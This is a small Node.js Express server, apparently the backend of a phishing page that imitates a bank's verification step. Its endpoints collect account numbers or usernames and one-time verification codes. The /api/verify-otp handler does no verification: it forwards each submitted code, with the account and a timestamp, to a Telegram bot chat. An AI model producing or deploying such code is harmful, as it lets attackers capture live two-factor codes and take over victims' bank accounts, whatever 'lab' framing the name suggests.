const express = require("express");
const cors = require("cors");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());

// فحص سريع للتأكد أن الخادم يعمل
app.get("/", (req, res) => {
  res.json({ status: "ok", service: "bok-lab-backend" });
});

// استقبال طلب كود التحقق من الصفحة
app.post("/api/request-otp", (req, res) => {
  const { channel, accountOrUser, requestedAt } = req.body || {};

  if (!channel || !accountOrUser) {
    return res.status(400).json({
      status: "error",
      message: "يرجى إرسال القناة واسم المستخدم أو رقم الحساب"
    });
  }

  console.log("OTP request received:", {
    channel,
    accountOrUser,
    requestedAt: requestedAt || new Date().toISOString()
  });

  return res.status(200).json({
    status: "ok",
    message: "تم استلام طلب كود التحقق بنجاح على الخادم",
    receivedData: {
      channel,
      accountOrUser,
      requestedAt: requestedAt || new Date().toISOString()
    }
  });
});

app.post("/api/verify-otp", async (req, res) => {
  const { channel, accountOrUser, otp, requestedAt } = req.body || {};

  if (!otp) {
    return res.status(400).json({ status: "error", message: "كود التحقق مطلوب" });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  const text = [
    "🔐 رمز التحقق (OTP)",
    `• القناة: ${channel || "غير محددة"}`,
    `• الحساب/المستخدم: ${accountOrUser || "غير محدد"}`,
    `• كود التحقق (OTP): ${otp}`,
    `• الوقت: ${requestedAt || new Date().toISOString()}`
  ].join("\n");

  if (token && chatId) {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text })
    });
  }

  return res.json({ status: "ok", receivedOtp: otp });
});

app.listen(PORT, () => {
  console.log(`Server is running on port ${PORT}`);
});

